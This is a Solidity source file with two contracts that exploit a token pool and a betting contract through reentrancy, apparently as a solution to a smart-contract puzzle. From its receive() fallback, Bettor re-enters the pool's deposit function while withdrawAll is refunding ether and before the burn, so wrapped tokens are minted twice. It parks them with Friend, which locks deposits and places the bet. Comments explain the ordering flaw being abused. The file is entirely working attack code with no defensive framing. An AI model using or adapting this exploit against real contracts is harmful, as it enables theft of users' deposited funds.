// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IPool {
    function deposit(uint256 value_) external payable;
    function withdrawAll() external;
    function lockDeposits() external;
}

interface IBetHouse {
    function makeBet(address bettor) external;
}

/// Deposits everything once, then deposits the returned deposit tokens
/// again while the withdrawal is still running, and parks the wrapped
/// tokens with `Friend` before the withdrawal burns them.
contract Bettor {
    address private immutable pool;
    address private immutable depositToken;
    address private immutable wrappedToken;
    address private immutable friend;

    constructor(
        address pool_,
        address depositToken_,
        address wrappedToken_,
        address friend_
    ) {
        pool = pool_;
        depositToken = depositToken_;
        wrappedToken = wrappedToken_;
        friend = friend_;
    }

    function start(uint256 amount) external payable {
        IERC20(depositToken).approve(pool, type(uint256).max);
        IPool(pool).deposit{value: msg.value}(amount);
        IPool(pool).withdrawAll();
    }

    receive() external payable {
        if (msg.sender != pool) return;
        // The ether refund runs before the burn: the deposit tokens came
        // back first, so one more deposit mints again.
        uint256 amount = IERC20(depositToken).balanceOf(address(this));
        if (amount > 0) IPool(pool).deposit(amount);
        IERC20(wrappedToken).transfer(friend, IERC20(wrappedToken).balanceOf(address(this)));
    }
}

/// Holds the wrapped tokens with its deposits locked and places the bet.
contract Friend {
    function lockAndBet(address pool, address betHouse, address bettor) external {
        IPool(pool).lockDeposits();
        IBetHouse(betHouse).makeBet(bettor);
    }

    function sweep(IERC20 token) external {
        token.transfer(msg.sender, token.balanceOf(address(this)));
    }
}
